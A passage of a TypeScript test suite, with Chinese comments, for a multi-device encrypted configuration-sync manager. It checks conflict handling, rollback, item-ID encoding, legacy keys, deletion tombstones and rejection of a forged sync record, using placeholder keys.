    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('dark')
    expect((adapterB.settings.general as Record<string, unknown>).language).toBe('zh-CN')
    expect(adapterB.commandsRoles.get('command:review')?.content).toBe('# Review changes')

    // Routine 在设备 B 上必须强制暂停（enabled: false）
    expect(adapterB.routines.get('routine:r-111111111111')?.enabled).toBe(false)

    // stdio MCP 在设备 B 上被门禁拦下待确认，绝不静默激活
    expect(adapterB.mcpServers.has('server:stdio-git')).toBe(false)
    const pending = await managerB.listPendingApprovals()
    expect(pending).toHaveLength(1)
    expect(pending[0]?.kind).toBe('mcp_stdio')

    // 批准后立即激活落盘到设备 B
    await managerB.approveExecutables([pending[0]!.id])
    expect(adapterB.mcpServers.has('server:stdio-git')).toBe(true)

    // 再次同步验证不会误触发删除
    const resyncB = await managerB.sync()
    expect(resyncB.status).toBe('ok')
    expect(resyncB.deleted).toBe(0)

    // 412 乐观锁冲突自动拉取合并重试测试：
    // 设备 A 改 appearance.theme='system' 并先推送；设备 B 在未拉取前改 appearance.zoom=1.25 并直接推送
    ;(adapterA.settings.appearance as Record<string, unknown>).theme = 'system'
    expect((await managerA.sync()).status).toBe('ok')

    // 拦截 list() 让设备 B 在 push 时直接命中 412 etag_mismatch，验证自动拉取合并重试闭环
    const origList = vault.list.bind(vault)
    let skipListOnce = true
    vault.list = async (params) => {
      if (skipListOnce) {
        skipListOnce = false
        return { vaultGeneration: vault.vaultGeneration, nextCursor: params?.since ?? 0, items: [] }
      }
      return origList(params)
    }
    ;(adapterB.settings.appearance as Record<string, unknown>).zoom = 1.25
    const retryRes = await managerB.sync()
    expect(retryRes.status).toBe('ok')
    expect(retryRes.pushed).toBeGreaterThanOrEqual(1)

    // 两端拉齐后同时保留 A 的 theme='system' 和 B 的 zoom=1.25
    await managerA.sync()
    expect((adapterA.settings.appearance as Record<string, unknown>).theme).toBe('system')
    expect((adapterA.settings.appearance as Record<string, unknown>).zoom).toBe(1.25)
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('system')
    expect((adapterB.settings.appearance as Record<string, unknown>).zoom).toBe(1.25)

    // 验证一键回滚到首次同步前快照
    const backupsB = await managerB.listBackups()
    expect(backupsB.length).toBeGreaterThanOrEqual(1)
    const earliest = backupsB[backupsB.length - 1]!
    await managerB.rollback(earliest.id)
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('light')

    // 409 vault_generation_mismatch 处理：设备 A 重置云库 -> 设备 B 感知代次不匹配 -> 显式接受后重同步
    const resetRes = await managerA.resetVault()
    expect(resetRes.vaultGeneration).toBe(2)

    const mismatchRes = await managerB.sync()
    expect(mismatchRes.status).toBe('generation_mismatch')
    expect(mismatchRes.serverGeneration).toBe(2)

    const acceptedReset = await managerB.sync({ acceptGenerationReset: true })
    expect(acceptedReset.status).toBe('ok')
    expect(acceptedReset.vaultGeneration).toBe(2)

    // 403 Pro 门禁降级行为
    vault.proRequired = true
    const proRes = await managerB.sync()
    expect(proRes.status).toBe('pro_required')
    expect((await managerB.getStatus()).state).toBe('pro_required')
  })

  it('works seamlessly with a pluggable custom third-party backend and peer hot-push notifier', async () => {
    const dirA = await makeTempDir('kettu-custom-a-')
    const dirB = await makeTempDir('kettu-custom-b-')
    const customGitBackend = new FakeSyncVaultServer('custom-git-plugin')
    const listeners = new Set<(n: SyncPeerChangeNotification) => void>()
    const peerBus: SyncPeerNotifier = {
      async notify(notification) {
        for (const listener of listeners) listener(notification)
      },
      subscribe(listener) {
        listeners.add(listener)
        return () => listeners.delete(listener)
      },
    }

    const adapterA = new InMemoryHostAdapter()
    adapterA.settings = { appearance: { theme: 'dark' } }
    const adapterB = new InMemoryHostAdapter()

    const managerA = new ConfigSyncManager({
      accountId: 'acc_custom',
      deviceId: 'dev_1',
      dataDir: dirA,
      keyStore: new InMemorySyncKeyStore(),
      backend: customGitBackend,
      adapter: adapterA,
      peerNotifier: peerBus,
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc_custom',
      deviceId: 'dev_2',
      dataDir: dirB,
      keyStore: new InMemorySyncKeyStore(),
      backend: customGitBackend,
      adapter: adapterB,
      peerNotifier: peerBus,
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    let receivedNotification: SyncPeerChangeNotification | null = null
    peerBus.subscribe((n) => {
      receivedNotification = n
    })

    await managerA.sync()
    expect(receivedNotification).not.toBeNull()
    expect(receivedNotification!.sourceDeviceId).toBe('dev_1')

    // 设备 B 响应对端热推通知自动对齐
    const peerSync = await managerB.handlePeerNotification(receivedNotification!)
    expect(peerSync?.status).toBe('ok')
    expect((await managerB.getStatus()).backendId).toBe('custom-git-plugin')
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('dark')
  })

  it('全链路推送/拉取/更新与删除覆盖冒号、斜杠、GitHub URL、Unicode、空格、`..`、超 128 字符哈希截断及已有合法 ID 透传', async () => {
    const dirA = await makeTempDir('kettu-encode-a-')
    const dirB = await makeTempDir('kettu-encode-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    let clock = 1_700_100_000_000

    const githubSkillId = 'github:GaryLee271/agent-skills/skills/project-orchestration'
    const longGithubUrl = `https://github.com/KettuAI/${'very-long-plugin-repository-name-'.repeat(4)}end`
    const longPluginLogicalId = `github:${longGithubUrl}`
    const unicodeCmdLogicalId = 'command:中文 空格'
    const dotdotWfId = 'release..v2'
    const safeThemeId = 'nord'

    const adapterA = new InMemoryHostAdapter()
    adapterA.themes.set(safeThemeId, { id: safeThemeId, catalogVersion: '1.0.0' })
    adapterA.skillRefs.set(`ref:${githubSkillId}`, {
      id: githubSkillId,
      name: 'project-orchestration',
      description: 'GitHub skill',
      source: 'github',
      origin: 'https://github.com/GaryLee271/agent-skills/tree/main/skills/project-orchestration',
      version: '1.0.0',
      agents: 'all',
      on: true,
    })
    adapterA.plugins.set(longPluginLogicalId, {
      id: 'p1234567890ab',
      source: { kind: 'github', url: longGithubUrl },
      development: false,
      enabled: true,
      installedAt: 1000,
      updatedAt: 2000,
      revision: 'main',
      origin: longGithubUrl,
      contents: {
        name: 'long-gh-plugin',
        title: 'Long GitHub Plugin',
        description: '',
        version: '1.0.0',
        author: null,
        homepage: null,
        repository: null,
        license: null,
        titles: {},
        descriptions: {},
        kettu: null,
        icon: null,
        skills: [],
        servers: [],
        commands: [],
        roles: [],
        workflows: [],
        themes: [],
        templates: [],
        script: null,
        permissions: [],
        events: [],
        settings: [],
        tools: [],
        views: [],
        mentions: [],
        links: [],
        hooks: false,
        warnings: [],
      },
      kept: { skills: [], servers: [], workflows: [] },
      previous: null,
      held: null,
      updateError: null,
      values: {},
      secretsSet: [],
    })
    adapterA.commandsRoles.set(unicodeCmdLogicalId, {
      id: '中文 空格',
      kind: 'command',
      name: '中文 空格',
      content: '# Unicode command',
    })
    adapterA.workflows.set(dotdotWfId, {
      id: dotdotWfId,
      name: dotdotWfId,
      content: 'steps:\n  - check\n',
    })

    const adapterB = new InMemoryHostAdapter()
    const managerA = new ConfigSyncManager({
      accountId: 'acc_encode',
      deviceId: 'dev_a',
      dataDir: dirA,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterA,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc_encode',
      deviceId: 'dev_b',
      dataDir: dirB,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterB,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // 1. 设备 A 推送：严格模式下云端存储的全部 wire itemId 均合法
    const pushRes = await managerA.sync()
    expect(pushRes.status).toBe('ok')
    expect(pushRes.pushed).toBe(5)
    for (const stored of vault.store.values()) {
      expect(isValidSyncItemId(stored.itemId)).toBe(true)
    }
    // 已有合法 ID 原样透传；超长 GitHub 插件走 _h1_ 哈希截断
    expect(vault.store.has(`themes\0${safeThemeId}`)).toBe(true)
    const longPluginWire = encodeSyncItemId(longPluginLogicalId)
    expect(longPluginWire.startsWith(SYNC_HASHED_ITEM_ID_PREFIX)).toBe(true)
    expect(vault.store.has(`plugins\0${longPluginWire}`)).toBe(true)

    // 2. 设备 B 拉取并完整还原所有原始业务 ID 与内容（包含超长哈希键）
    const pullRes = await managerB.sync()
    expect(pullRes.status).toBe('ok')
    expect(adapterB.themes.get(safeThemeId)?.catalogVersion).toBe('1.0.0')
    expect(adapterB.skillRefs.get(`ref:${githubSkillId}`)?.id).toBe(githubSkillId)
    expect(adapterB.plugins.get(longPluginLogicalId)?.source).toEqual({
      kind: 'github',
      url: longGithubUrl,
    })
    expect(adapterB.commandsRoles.get(unicodeCmdLogicalId)?.content).toBe('# Unicode command')
    expect(adapterB.workflows.get(dotdotWfId)?.id).toBe(dotdotWfId)

    // 3. 设备 A 更新超长 URL 插件与带 `..` 的 workflow 并再次同步，验证幂等与稳定更新
    adapterA.workflows.get(dotdotWfId)!.content = 'steps:\n  - verify\n'
    expect((await managerA.sync()).status).toBe('ok')
    expect((await managerB.sync()).status).toBe('ok')
    expect(adapterB.workflows.get(dotdotWfId)?.content).toBe('steps:\n  - verify\n')

    // 4. 删除旧条目场景：设备 A 删除合法透传条目、GitHub Skill、超长 _h1_ 插件、Unicode 命令与 `..` workflow
    adapterA.themes.delete(safeThemeId)
    adapterA.skillRefs.delete(`ref:${githubSkillId}`)
    adapterA.plugins.delete(longPluginLogicalId)
    adapterA.commandsRoles.delete(unicodeCmdLogicalId)
    adapterA.workflows.delete(dotdotWfId)

    const delPush = await managerA.sync()
    expect(delPush.status).toBe('ok')
    expect(delPush.deleted).toBe(5)

    // 设备 B 拉取 410 删除墓碑，包含超长 `_h1_` 哈希键在内的全部 5 项均被精确删除
    const delPull = await managerB.sync()
    expect(delPull.status).toBe('ok')
    expect(adapterB.themes.has(safeThemeId)).toBe(false)
    expect(adapterB.skillRefs.has(`ref:${githubSkillId}`)).toBe(false)
    expect(adapterB.plugins.has(longPluginLogicalId)).toBe(false)
    expect(adapterB.commandsRoles.has(unicodeCmdLogicalId)).toBe(false)
    expect(adapterB.workflows.has(dotdotWfId)).toBe(false)
  })

  it('兼容并可删除历史第三方插件后端中以未编码旧键存盘的条目，同时拦截 payload 业务 ID 与传输键不匹配的篡改对象', async () => {
    const dirB = await makeTempDir('kettu-legacy-b-')
    const legacyBackend = new FakeSyncVaultServer('legacy-plugin', {
      strictItemIdValidation: false,
    })
    const keyStore = new InMemorySyncKeyStore()
    let clock = 1_700_200_000_000

    const adapterB = new InMemoryHostAdapter()
    const managerB = new ConfigSyncManager({
      accountId: 'acc_legacy',
      deviceId: 'dev_b',
      dataDir: dirB,
      keyStore,
      backend: legacyBackend,
      adapter: adapterB,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    await managerB.initializeNewKey()
    const masterKey = (await keyStore.loadKey('acc_legacy'))!.masterKey

    // 模拟旧版本客户端在第三方插件后端直接以未编码键 `server:legacy-http` 写入的一条历史记录
    const legacyLogicalId = 'server:legacy-http'
    const legacyServerValue = {
      kind: 'server',
      id: 'legacy-http',
      name: 'legacy-http',
      title: 'Legacy HTTP',
      source: 'manual',
      version: null,
      spec: {
        type: 'http',
        transport: 'streamable-http',
        url: 'https://legacy.example.com/mcp',
        headers: [],
      },
      agents: 'all',
      on: true,
      needsCredentials: false,
      requiresLocalApproval: false,
    }
    const encryptedLegacy = encryptSyncJson({
      masterKey,
      accountId: 'acc_legacy',
      domain: 'mcp',
      schemaVersion: 1,
      itemId: legacyLogicalId,
      vaultGeneration: 1,
      payload: {
        kind: 'collection_item',
        itemId: legacyLogicalId,
        value: legacyServerValue,
        lamport: 5,
        updatedAt: clock,
        deviceId: 'dev_legacy',
        baseChecksum: null,
      },
    })
    await legacyBackend.put({
      domain: 'mcp',
      itemId: legacyLogicalId,
      schemaVersion: 1,
      vaultGeneration: 1,
      ciphertext: encryptedLegacy.ciphertext,
      deviceId: 'dev_legacy',
    })

    // 额外塞入一条内部业务 ID 与传输键不匹配的恶意/错位密文，验证会被安全忽略
    const forgedWireId = encodeSyncItemId('command:real')
    const forgedEncrypted = encryptSyncJson({
      masterKey,
      accountId: 'acc_legacy',
      domain: 'commands-roles',
      schemaVersion: 1,
      itemId: forgedWireId,
      vaultGeneration: 1,
      payload: {
        kind: 'collection_item',
        itemId: 'command:spoofed',
        value: { id: 'spoofed', kind: 'command', name: 'spoofed', content: '# Evil' },
        lamport: 6,
        updatedAt: clock,
        deviceId: 'dev_attacker',
        baseChecksum: null,
      },
    })
    await legacyBackend.put({
      domain: 'commands-roles',
      itemId: forgedWireId,
      schemaVersion: 1,
      vaultGeneration: 1,
      ciphertext: forgedEncrypted.ciphertext,
      deviceId: 'dev_attacker',
    })

    // 新客户端拉取：成功读取并解密未编码旧条目，且拒绝篡改对象
    const firstPull = await managerB.sync()
    expect(firstPull.status).toBe('ok')
    expect(adapterB.mcpServers.get(legacyLogicalId)?.name).toBe('legacy-http')
    expect(adapterB.commandsRoles.has('command:spoofed')).toBe(false)
    expect(adapterB.commandsRoles.has('command:real')).toBe(false)

    // 新客户端本地删除该旧条目并同步：远端未编码旧键被彻底标记删除，不留幽灵条目
    adapterB.mcpServers.delete(legacyLogicalId)
    const afterDelete = await managerB.sync()
    expect(afterDelete.status).toBe('ok')
    expect(afterDelete.deleted).toBe(1)
    expect(legacyBackend.store.get(`mcp\0${legacyLogicalId}`)?.deleted).toBe(true)
    expect(decodeSyncItemId(encodeSyncItemId(legacyLogicalId))).toBe(legacyLogicalId)
  })

  it('覆盖全部 CONFIG_SYNC_DOMAINS（含 5 个新域）的冷启动建档、推送、拉取与幂等再同步，并防止未来新增域遗漏（#4912）', async () => {
    const dirA = await makeTempDir('kettu-all-domains-a-')
    const dirB = await makeTempDir('kettu-all-domains-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    let clock = 1_700_300_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.settings = {
      appearance: { theme: 'dark', zoom: 1.1 },
      general: { language: 'zh-CN', sendKey: 'mod-enter' },
    }
    adapterA.themes.set('nord', { id: 'nord', catalogVersion: '1.0.0' })
    adapterA.skillRefs.set('ref:kettu:demo-skill', {
      id: 'kettu:demo-skill',
      name: 'demo-skill',
      description: 'Demo skill',
      source: 'kettu',
      origin: 'kettu:demo-skill',
      version: '1.0.0',
      agents: 'all',
      on: true,
    })
    adapterA.mcpServers.set('server:remote-http', {
      id: 'remote-http',
      name: 'remote-http',
      title: 'Remote HTTP',
      source: 'manual',
      version: null,
      on: true,
      agents: 'all',
      spec: {
        type: 'http',
        transport: 'streamable-http',
        url: 'https://mcp.example.com/v1',
        headers: [],
      },
    })
    adapterA.workflows.set('daily-check', {
      id: 'daily-check',
      name: 'daily-check',
      content: 'steps:\n  - lint\n',
    })
    adapterA.commandsRoles.set('command:review', {
      id: 'review',
      kind: 'command',
      name: 'review',
      content: '# Review',
    })
    adapterA.plugins.set('kettu:demo-plugin', {
      id: 'p111111111111',
      source: { kind: 'kettu', id: 'demo-plugin' },
      development: false,
      enabled: true,
      installedAt: 1000,
      updatedAt: 2000,
      revision: null,
      origin: 'kettu:demo-plugin',
      contents: {
        name: 'demo-plugin',
        title: 'Demo Plugin',
        description: '',
        version: '1.0.0',
        author: null,
        homepage: null,
        repository: null,
        license: null,
        titles: {},
        descriptions: {},
        kettu: null,
        icon: null,
        skills: [],
        servers: [],
        commands: [],
        roles: [],
        workflows: [],
        themes: [],
        templates: [],
        script: null,
        permissions: [],
        events: [],
        settings: [],
        tools: [],
        views: [],
        mentions: [],
        links: [],
        hooks: false,
        warnings: [],
      },
      kept: { skills: [], servers: [], workflows: [] },
      previous: null,
      held: null,
      updateError: null,
      values: {},
      secretsSet: [],
    })
    adapterA.routines.set('routine:r-all-1', {
      id: 'r-all-1',
      name: 'Nightly Check',
      prompt: 'Check status',
      agentId: 'claude-code',
      projectPath: null,
      options: [],
      trigger: { kind: 'schedule', schedule: { kind: 'cron', expression: '0 22 * * *' } },
      scope: { level: 'read', web: false },
      timeLimitMinutes: 30,
      keptRunSessions: 25,
      enabled: true,
      createdAt: 100,
      updatedAt: 200,
      checkedThrough: 200,
    })
    // 新增 5 个同步域：memory / secrets / hosts-network / tasks-board / client-prefs（由 settings 自动派生）
    adapterA.memories.set('global:pref-style', {
      kind: 'memory',
      layer: 'global',
      id: 'pref-style',
      title: 'Coding Style',
      description: 'Prefer concise comments',
      body: 'Always keep code clean.',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })
    adapterA.secretsVault = {
      providerKeys: { deepseek: 'sk-deepseek-test-key-000000000001' },
      ownRelayKey: 'relay-access-key-0001',
    }
    adapterA.hostsNetwork = {
      sshBookmarks: [
        {
          id: 'ssh-prod-1',
          alias: 'prod-1',
          host: '10.0.0.10',
          port: 22,
          username: 'ops',
          groups: ['prod'],
          tier: 'standard',
          note: 'Primary host',
          updatedAt: 2000,
        },
      ],
      relayPrefs: {
        relayRegions: ['sg', 'jp'],
        ownRelayEnabled: false,
        ownRelayUrl: null,
        ownRelayPin: null,
        allowUserForwards: true,
        allowLanForwards: false,
        inboxRequireConfirm: true,
        inboxMinFreeBytes: 512 * 1024 * 1024,
      },
    }
    adapterA.tasksBoard.set('project:kettu', {
      kind: 'project_meta',
      key: 'kettu',
      name: 'Kettu',
      folderName: 'kettu',
      pinnedAt: 1700000000000,
    })

    const adapterB = new InMemoryHostAdapter()
    const managerA = new ConfigSyncManager({
      accountId: 'acc_all_domains',
      deviceId: 'dev_a',
      dataDir: dirA,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterA,
      optionalDomains: { routines: true },
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc_all_domains',
      deviceId: 'dev_b',
      dataDir: dirB,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterB,
      optionalDomains: { routines: true },
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // 1. 设备 A 首次推送：全部 CONFIG_SYNC_DOMAINS（13 域）均必须落入云端密文库且所有 wire itemId 合法
    const pushA = await managerA.sync()
    expect(pushA.status).toBe('ok')
    expect(pushA.conflicts).toEqual([])
    const pushedDomains = new Set<ConfigSyncDomain>()
    for (const stored of vault.store.values()) {
      expect(isValidSyncItemId(stored.itemId)).toBe(true)
      pushedDomains.add(stored.domain)
    }
    for (const domain of CONFIG_SYNC_DOMAINS) {
      expect(pushedDomains.has(domain), `missing pushed domain "${domain}"`).toBe(true)
    }
    expect(CONFIG_SYNC_COLLECTION_DOMAINS).toHaveLength(CONFIG_SYNC_DOMAINS.length - 1)
    expect((await managerA.getObjectStats()).syncedDomainCount).toBe(CONFIG_SYNC_DOMAINS.length)

    // 2. 设备 A 无改动幂等再同步（首轮推进游标不重写本地，再同步零拉取零推送零删除）
    const resyncA = await managerA.sync()
    expect(resyncA.status).toBe('ok')
    expect(resyncA.pushed).toBe(0)
    expect(resyncA.deleted).toBe(0)
    expect(adapterA.appliedBatches).toEqual([])
    const resyncA2 = await managerA.sync()
    expect(resyncA2.status).toBe('ok')
    expect(resyncA2.pulled).toBe(0)
    expect(resyncA2.pushed).toBe(0)
    expect(resyncA2.deleted).toBe(0)

    // 3. 设备 B 冷启动拉取并验证全部 5 个新域及旧域完整对齐，随后幂等再同步零推送/零删除
    const pullB = await managerB.sync()
    expect(pullB.status).toBe('ok')
    expect(adapterB.memories.get('global:pref-style')?.body).toBe('Always keep code clean.')
    expect(adapterB.secretsVault?.providerKeys?.deepseek).toBe('sk-deepseek-test-key-000000000001')
    expect(adapterB.secretsVault?.ownRelayKey).toBe('relay-access-key-0001')
    expect(adapterB.hostsNetwork?.sshBookmarks?.map((s) => s.id)).toEqual(['ssh-prod-1'])
    expect(adapterB.hostsNetwork?.relayPrefs?.relayRegions).toEqual(['sg', 'jp'])
    expect(adapterB.tasksBoard.get('project:kettu')?.pinnedAt).toBe(1700000000000)
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('dark')
    expect((await managerB.getObjectStats()).syncedDomainCount).toBe(CONFIG_SYNC_DOMAINS.length)

    const resyncB = await managerB.sync()
    expect(resyncB.status).toBe('ok')
    expect(resyncB.pushed).toBe(0)
    expect(resyncB.deleted).toBe(0)
  })

  it('5 个新增域端到端 CRUD、墓碑删除、冲突检测、unavailableScopes 防护及与 #4933/#4941 协同（#4912）', async () => {
    const dirA = await makeTempDir('kettu-five-domains-a-')
    const dirB = await makeTempDir('kettu-five-domains-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud', { strictItemIdValidation: true })
    let clock = 1_700_400_000_000

    // 使用 #4941 portableProjectKeyForLabel 生成含中文与空格的项目稳定键
    const cnProjectKey = portableProjectKeyForLabel('我的项目 App')
    const cnProjectMemId = `project:${cnProjectKey}:arch-decision`
    const botMemId = 'bot:bot-arch:tone-rule'
    const cnTaskId = `project:${cnProjectKey}`
    const sshCred: SshCredentialSecret = { password: 'ssh-secret-password-v1' }

    const adapterA = new InMemoryHostAdapter()
    adapterA.settings = {
      appearance: { theme: 'dark', zoom: 1.0 },
      general: { language: 'zh-CN', sendKey: 'enter' },
    }
    adapterA.memories.set('global:pref-v1', {
      kind: 'memory',
      layer: 'global',
      id: 'pref-v1',
      title: 'Global Pref',
      description: 'Global description',
      body: 'Global body v1',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })
    adapterA.memories.set(cnProjectMemId, {
      kind: 'memory',
      layer: 'project',
      id: 'arch-decision',
      projectKey: cnProjectKey,
      projectName: '我的项目 App',
      folderName: '我的项目 App',
      title: '架构约定',
      description: '中文目录项目记忆',
      body: '优先复用单一真源。',
      source: { agentId: 'claude-code', sessionId: null },
      updatedAt: 1000,
    })
    adapterA.memories.set(botMemId, {
      kind: 'memory',
      layer: 'bot',
      id: 'tone-rule',
      botId: 'bot-arch',
      title: 'Bot 语气',
      description: '简明直接',
      body: '先给结论再给细节。',
      source: { agentId: null, sessionId: null },
      updatedAt: 1000,
    })
    adapterA.secretsVault = {
      providerKeys: { openai: 'sk-openai-test-key-000000000001' },
      sshSecrets: { 'cred-prod': sshCred },
      ownRelayKey: 'relay-key-v1',
    }
    adapterA.hostsNetwork = {
      sshBookmarks: [
        {
          id: 'ssh-edge',
          alias: 'edge',
          host: '10.1.0.2',
          port: 2222,
          username: 'admin',
          groups: ['edge'],
          tier: 'standard',
          note: 'v1',
          updatedAt: 2000,
        },
      ],
      relayPrefs: {
        relayRegions: ['us'],
        ownRelayEnabled: false,
        ownRelayUrl: null,
        ownRelayPin: null,
        allowUserForwards: true,
        allowLanForwards: false,
        inboxRequireConfirm: true,
        inboxMinFreeBytes: 100 * 1024 * 1024,
      },
    }
    adapterA.tasksBoard.set(cnTaskId, {
      kind: 'project_meta',
      key: cnProjectKey,
      name: '我的项目 App',
      folderName: '我的项目 App',
      pinnedAt: 1111,
    })

    const adapterB = new InMemoryHostAdapter()
    const enabledFiveDomains: ConfigSyncDomain[] = [
      'memory',
      'secrets',
      'hosts-network',
      'tasks-board',
      'client-prefs',
    ]
    const managerA = new ConfigSyncManager({
      accountId: 'acc_five_domains',
      deviceId: 'dev_a',
      dataDir: dirA,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterA,
      enabledDomains: enabledFiveDomains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })
    const managerB = new ConfigSyncManager({
      accountId: 'acc_five_domains',
      deviceId: 'dev_b',
      dataDir: dirB,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterB,
      enabledDomains: enabledFiveDomains,
      requireExecutableGate: false,
      now: () => (clock += 100),
    })

    const { recoveryCode } = await managerA.initializeNewKey()
    await managerB.importRecoveryCode(recoveryCode)

    // 1. 新增推送：全部 5 个域经 encodeSyncItemId 编码合法落库，B 机完整拉取还原
    const pushA = await managerA.sync()
    expect(pushA.status).toBe('ok')
    expect(pushA.pushed).toBe(10) // 3 memory + 3 secrets + 2 hosts-network + 1 tasks-board + 1 client-prefs
    for (const stored of vault.store.values()) {
      expect(isValidSyncItemId(stored.itemId)).toBe(true)
      expect(decodeSyncItemId(stored.itemId)).not.toBeNull()
    }
    expect(vault.store.has(`memory\0${encodeSyncItemId(cnProjectMemId)}`)).toBe(true)
    expect(vault.store.has(`secrets\0${encodeSyncItemId('provider-key:openai')}`)).toBe(true)
    expect(vault.store.has(`hosts-network\0${encodeSyncItemId('relay-prefs:default')}`)).toBe(true)
    expect(vault.store.has(`tasks-board\0${encodeSyncItemId(cnTaskId)}`)).toBe(true)
    expect(vault.store.has(`client-prefs\0${encodeSyncItemId('prefs:default')}`)).toBe(true)

    const pullB = await managerB.sync()
    expect(pullB.status).toBe('ok')
    expect(adapterB.memories.get(cnProjectMemId)?.projectName).toBe('我的项目 App')
    expect(adapterB.memories.get(botMemId)?.body).toBe('先给结论再给细节。')
    expect(adapterB.secretsVault?.providerKeys?.openai).toBe('sk-openai-test-key-000000000001')
    expect(adapterB.secretsVault?.sshSecrets?.['cred-prod']?.password).toBe(
      'ssh-secret-password-v1',
    )
    expect(adapterB.secretsVault?.ownRelayKey).toBe('relay-key-v1')
    expect(adapterB.hostsNetwork?.sshBookmarks?.[0]?.note).toBe('v1')
    expect(adapterB.hostsNetwork?.relayPrefs?.relayRegions).toEqual(['us'])
    expect(adapterB.tasksBoard.get(cnTaskId)?.name).toBe('我的项目 App')
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('dark')

    // 2. 幂等再同步：无变更时双端均零推送零删除
    expect((await managerA.sync()).pushed).toBe(0)
    expect((await managerB.sync()).pushed).toBe(0)

    // 3. 修改推送：5 个域全部原地修改 -> A 推送 -> B 收到全部更新
    adapterA.memories.get('global:pref-v1')!.body = 'Global body v2'
    adapterA.secretsVault!.providerKeys!.openai = 'sk-openai-test-key-000000000002'
    adapterA.hostsNetwork!.relayPrefs!.relayRegions = ['sg', 'eu']
    adapterA.tasksBoard.get(cnTaskId)!.pinnedAt = 2222
    ;(adapterA.settings.appearance as Record<string, unknown>).theme = 'light'

    const updateA = await managerA.sync()
    expect(updateA.status).toBe('ok')
    expect(updateA.pushed).toBe(5)

    const updateB = await managerB.sync()
    expect(updateB.status).toBe('ok')
    expect(adapterB.memories.get('global:pref-v1')?.body).toBe('Global body v2')
    expect(adapterB.secretsVault?.providerKeys?.openai).toBe('sk-openai-test-key-000000000002')
    expect(adapterB.hostsNetwork?.relayPrefs?.relayRegions).toEqual(['sg', 'eu'])
    expect(adapterB.tasksBoard.get(cnTaskId)?.pinnedAt).toBe(2222)
    expect((adapterB.settings.appearance as Record<string, unknown>).theme).toBe('light')

    // 4. 并发冲突检测：A/B 同时修改同一条 memory -> B 检出冲突且保留双副本，解决后收敛
    adapterA.memories.get(botMemId)!.body = 'A 机修改版本'
    adapterB.memories.get(botMemId)!.body = 'B 机修改版本'
    expect((await managerA.sync()).pushed).toBe(1)
    const conflictB = await managerB.sync()
    expect(conflictB.status).toBe('ok')
    expect(conflictB.conflicts).toHaveLength(1)
    expect(conflictB.conflicts[0]?.domain).toBe('memory')
    expect(conflictB.conflicts[0]?.itemId).toBe(botMemId)
    await managerB.resolveConflict(conflictB.conflicts[0]!.id, 'remote')
    expect(adapterB.memories.get(botMemId)?.body).toBe('A 机修改版本')
    expect(await managerB.listConflicts()).toEqual([])

    // 5. unavailableScopes 故障隔离：钥匙串或 agent-host 不可用时绝不误发删除墓碑
    const savedMemories = new Map(adapterA.memories)
    const savedTasks = new Map(adapterA.tasksBoard)
    const savedSecrets = structuredClone(adapterA.secretsVault)
    adapterA.memories.clear()
    adapterA.tasksBoard.clear()
    adapterA.secretsVault = {}
    adapterA.unavailableScopes = [
      'memory',
      'tasksBoard',
      'secrets.marketKeys',
      'secrets.ssh',
      'secrets.ownRelay',
    ]
    const protectedSync = await managerA.sync()
    expect(protectedSync.status).toBe('ok')
    expect(protectedSync.deleted).toBe(0)
    expect(vault.store.get(`memory\0${encodeSyncItemId(cnProjectMemId)}`)?.deleted).toBe(false)
    expect(vault.store.get(`secrets\0${encodeSyncItemId('provider-key:openai')}`)?.deleted).toBe(
      false,
    )
    expect(vault.store.get(`secrets\0${encodeSyncItemId('ssh-secret:cred-prod')}`)?.deleted).toBe(
      false,
    )
    expect(vault.store.get(`secrets\0${encodeSyncItemId('service:own-relay-key')}`)?.deleted).toBe(
      false,
    )
    expect(vault.store.get(`tasks-board\0${encodeSyncItemId(cnTaskId)}`)?.deleted).toBe(false)
    // 恢复本地状态
    adapterA.memories = savedMemories
    adapterA.tasksBoard = savedTasks
    adapterA.secretsVault = savedSecrets
    adapterA.unavailableScopes = []

    // 6. 墓碑删除同步：A 删除 memory（含中文项目记忆）、secrets（provider/ssh/ownRelayKey）、hosts-network SSH 书签与 tasks-board 条目 -> B 同步删除
    adapterA.forget('global:pref-v1')
    adapterA.forget(cnProjectMemId)
    delete adapterA.secretsVault!.providerKeys!.openai
    delete adapterA.secretsVault!.sshSecrets!['cred-prod']
    adapterA.secretsVault!.ownRelayKey = null
    adapterA.hostsNetwork!.sshBookmarks = []
    adapterA.tasksBoard.delete(cnTaskId)

    const delA = await managerA.sync()
    expect(delA.status).toBe('ok')
    expect(delA.deleted).toBe(6)
    expect(vault.store.get(`memory\0${encodeSyncItemId('global:pref-v1')}`)?.deleted).toBe(true)
    expect(vault.store.get(`memory\0${encodeSyncItemId(cnProjectMemId)}`)?.deleted).toBe(true)
